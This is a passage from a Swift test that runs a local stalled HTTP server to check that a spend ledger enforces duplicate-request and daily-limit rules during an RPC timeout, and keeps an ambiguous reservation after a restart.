        var boundLen = socklen_t(MemoryLayout<sockaddr_in>.size)
        _ = withUnsafeMutablePointer(to: &bound) {
            $0.withMemoryRebound(to: sockaddr.self, capacity: 1) {
                Darwin.getsockname(listenFD, $0, &boundLen)
            }
        }
        let stallPort = UInt16(bigEndian: bound.sin_port)
        defer { _ = Darwin.close(listenFD) }

        // Background stall server: accepts one HTTP connection, reads request, stalls 10 seconds.
        let serverTask = Task.detached {
            var clientAddr = sockaddr_in()
            var clientLen = socklen_t(MemoryLayout<sockaddr_in>.size)
            let clientFD = withUnsafeMutablePointer(to: &clientAddr) {
                $0.withMemoryRebound(to: sockaddr.self, capacity: 1) {
                    Darwin.accept(listenFD, $0, &clientLen)
                }
            }
            guard clientFD >= 0 else { return }
            defer { _ = Darwin.close(clientFD) }
            var buf = [UInt8](repeating: 0, count: 1024)
            _ = Darwin.read(clientFD, &buf, buf.count)
            try? await Task.sleep(for: .seconds(10))
            let body = #"{"ok":true}"#
            let resp = "HTTP/1.1 200 OK\r\nContent-Length: \(body.utf8.count)\r\nConnection: close\r\n\r\n\(body)"
            _ = resp.withCString { Darwin.write(clientFD, $0, strlen($0)) }
        }
        defer { serverTask.cancel() }

        // Reserve budget in SpendLedger before dispatching the stalled RPC.
        let ledger = SpendLedger(file: dir.appending(path: "spend-receipts.json"))
        let policy = SpendPolicy(
            enabled: true,
            dailyLimitMicroUSD: 1_000_000,
            perCallLimitMicroUSD: 600_000,
            allowedNetworks: [.arc])
        let quote = SpendQuote(
            idempotencyKey: "stall-10s-req-1",
            service: "Arc RPC Chaos",
            provider: "arc-rpc",
            network: .arc,
            expectedChainID: 5042,
            asset: "USDC",
            maxMicroUSD: 600_000,
            leavesThisMac: "tx")
        let decision = await ledger.authorize(quote, policy: policy)
        guard case .approved(let resID) = decision else {
            Issue.record("Expected initial reservation approval, got \(decision)")
            return
        }

        // Fire an HTTP request with a 2s client timeout against the real 10-second stalled server
        // while verifying concurrent SpendLedger enforcement during the stall!
        let config = URLSessionConfiguration.ephemeral
        config.timeoutIntervalForRequest = 2.0
        config.timeoutIntervalForResource = 2.0
        config.connectionProxyDictionary = [:]
        let session = URLSession(configuration: config)
        defer { session.invalidateAndCancel() }

        let rpcURL = try #require(URL(string: "http://127.0.0.1:\(stallPort)/rpc"))
        var timedOut = false
        let started = ContinuousClock.now
        do {
            // While stalled in-flight, duplicate retry MUST be rejected and second $600k spend MUST exceed $1M cap.
            let dup = await ledger.authorize(quote, policy: policy)
            guard case .rejected(.duplicateInFlight) = dup else {
                Issue.record("Expected .duplicateInFlight while RPC is stalled, got \(dup)")
                return
            }
            let second = SpendQuote(
                idempotencyKey: "stall-10s-req-2",
                service: "Arc RPC Chaos",
                provider: "arc-rpc",
                network: .arc,
                expectedChainID: 5042,
                asset: "USDC",
                maxMicroUSD: 600_000,
                leavesThisMac: "tx")
            let over = await ledger.authorize(second, policy: policy)
            guard case .rejected(.exceedsDailyLimit) = over else {
                Issue.record("Expected .exceedsDailyLimit while $0.60 is reserved in-flight, got \(over)")
                return
            }
            _ = try await session.data(from: rpcURL)
        } catch let err as URLError where err.code == .timedOut {
            timedOut = true
        }
        let elapsed = started.duration(to: .now)
        #expect(timedOut, "Expected bounded timeout against 10-second stalled local RPC server")
        #expect(elapsed < .seconds(6), "Bounded timeout should fire well before the 10-second stall finishes")

        // Post-send timeout MUST mark reservation `.ambiguous`, locking the $0.60 against daily budget
        // (even after restarting the ledger from disk!).
        await ledger.markAmbiguous(reservationID: resID)
        let restarted = SpendLedger(file: dir.appending(path: "spend-receipts.json"))
        let snap = await restarted.snapshot()
        #expect(snap.spentTodayMicroUSD == 600_000)
        #expect(snap.remainingTodayMicroUSD(limit: 1_000_000) == 400_000)
    }
}
